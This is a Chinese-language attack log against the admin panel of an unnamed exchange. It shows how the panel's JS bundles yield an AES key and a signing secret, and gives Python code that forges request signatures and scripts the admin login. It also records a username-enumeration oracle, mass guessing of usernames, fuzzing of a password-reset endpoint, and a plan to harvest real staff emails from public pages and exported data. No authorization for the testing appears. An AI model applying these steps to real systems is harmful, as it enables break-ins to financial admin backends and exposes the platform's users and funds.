# Vue admin 面板实战记录（2026-11）

目标：某交易所 `admin.<domain>`（Vue SPA + nginx + Spring Boot），C 端 API 被全局拦截器锁死，后台面板成了入口。

## 1. bundle 抓取清单

| 文件 | 内容 |
|---|---|
| `views-common-login-vue.<hash>.js` | 登录逻辑 + AES 密钥（函数默认参数） |
| `static/js/app.<hash>.js` | axios 拦截器（签名四件套）+ `adornUrl` 定义 |
| `customer-purge/customer-purge.js` | `/user/purge/*`（批量删用户） |
| `funds-center/funds-center.js` | admin token 在 cookie `Authorization`，user token 在 `localStorage.spToken` |
| `wallet-network/*` | 提现/充值网络 |
| `finance-v2/*` | 财务对账 |

从 `customer-purge.js` 里直接读到 `/user/purge/capability` → 顺着找到管理 API 前缀是 `/api/user/*`（不是 `/api/sys/*`）。**一个页面的 bundle 就能定出整个管理前缀。**

## 2. 实测状态码全表

| 请求 | 响应 | 判读 |
|---|---|---|
| `GET /api/v1/contact/list` 无签名 | `{"timestamp","status":201,"error":"Created","path":"/v1/contact/list"}` | 201=无 handler；`path` 暴露剥前缀后路由 |
| `GET /api/sys/user/list` | `208 Already Reported` | 同上，另一方法版本 |
| `POST /api/adminLogin` 无签名 | `201` | 签名闸未过 |
| `POST /api/adminLogin` 带签名 | `{"code":1,"msg":"账号或密码不正确"}` | **业务层，已穿透** |
| `GET /api/user/purge/capability` | `{"code":403,"msg":"您的账号已过期…"}` | 路由存在，缺 token |
| `GET /api/adminRegister` | 同上 403 业务体 | 路由存在 |
| `POST /api/adminLogin` 传 `{}` | `JSON parse error ... java.lang.String` | Spring/Jackson |
| `GET /` | 200 + SPA HTML | 兜底页，无信息 |
| `POST /actuator/*` | 200 + SPA HTML | 不直连 |

## 3. 签名复刻

```js
// app.<hash>.js 请求拦截器
config.headers["Authorization"] = Vue.cookie.get("Authorization");
config.headers["Systemrandom"]  = random;        // 6 位数字
config.headers["Tissuepaper"]   = ts;            // 毫秒时间戳
config.headers["Sign"]          = md5(secret + ts + random).toUpperCase();
```

`secret` = 前端 `VUE_APP_KEY` = v1 UUID 格式（`xxxxxxxx-xxxx-1xxx-xxxx-xxxxxxxxxxxx`），明文在 bundle 里。

Python：

```python
import hashlib, time, random
rand = "".join(random.choices("0123456789", k=6))
ts   = str(int(time.time() * 1000))
sign = hashlib.md5((SECRET + ts + rand).encode()).hexdigest().upper()
H = {"Sign": sign, "Systemrandom": rand, "Tissuepaper": ts, "Content-Type": "application/json"}
```

## 4. 登录链路

```python
enc = base64.b64encode(AES.new(KEY.encode(), AES.MODE_ECB).encrypt(pad(pw.encode(), 16))).decode()
r = s.post(B + "/api/adminLogin", json={"userName": u, "passWord": enc}, headers=H)
# code=0 → data.accessToken → cookie Authorization
```

`adminLogin` 在 nginx 侧剥掉 `/api` 后变成 `/adminLogin`——**剥前缀是常态，201 里回吐的 `path` 就是真实路由**。

## 5. 请求编码对照实验（同一端点）

| 编码 | 结果 |
|---|---|
| JSON `{"username":"x","password":"y"}` | 「仅支持电子邮箱注册和登录」← 假象 |
| form `username=x&password=y` | 「用户不存在」← 真实业务分支 |

结论：**策略类文案 = 字段没绑上**。先把 `postFormData` vs `post` 分清楚，再去调字段名。

顺带：form 路径的小写 `username` 与 JSON 路径的驼峰 `userName` 是两套 DTO，混用会同时踩两个坑。

## 6. 未授权面实测明细

```
GET  /api/user/getImageCode                  → 200 {"code":"<base64 jpg>","key":"<uuid>"}
GET  /api/user/getUserNameVerifTarget?username=X → {"code":1,"msg":"用户名不存在"}   # oracle
POST /api/user/login  (form)                 → {"code":1,"msg":"用户不存在"}
POST /api/user/resetPsw (form)               → 空参: 用户名不能为空
                                             → +username: 密码不能为空
                                             → +password: 验证类型不能为空
GET  /api/syspara!getSyspara.action?code=X   → {"data":{},"code":0,"succeed":true}
```

`resetPsw` 状态机推了三层后卡住：「验证类型」试了 71 个字段名变体（驼峰/下划线/拼音/中文/数组）全部报同一句；给 `email`/`mobile`/`googleCode`/`code`/`key` 赋值也不推导。判定：该值由 `getUserNameVerifTarget` 返回体注入，不是客户端参数。

`syspara` 参数名是 `code`（`code=emailSuffix` 就返回 `succeed:true`），但该表为空，换 100 个 key 全空 → 不是字段名问题，是没数据。

## 7. 用户名空间判定

127 个候选全「用户名不存在」：

- 通用名：`admin`/`root`/`test`/`user`/`kefu`/`service`/`manager`/`demo`
- 邮箱：9 个域名（`qq.com`/`163.com`/`gmail.com`/`outlook.com`/`126.com`/`foxmail.com`/`sina.com`/`aliyun.com`/自建域名）× 9 个前缀（`admin`/`root`/`info`/`service`/`kefu`/`support`/`contact`/`master`/`webmaster`）

结论：空间是邮箱且非通用名 → 停止铺字典，转去挖真实邮箱（客服话术页、下载说明、备案信息、兄弟系统导出数据）。

## 8. 收尾自检

- [ ] 同路径带/不带签名各打一次，`201 → 业务 JSON` 对照组在案
- [ ] `adornUrl("` 全量导出，端点清单落盘
- [ ] 豁免端点每条空参验过字段名
- [ ] 用户名 oracle 跑过一轮，空间形态有结论
- [ ] 卡点定性写进报告（技术面已完成 / 缺身份）
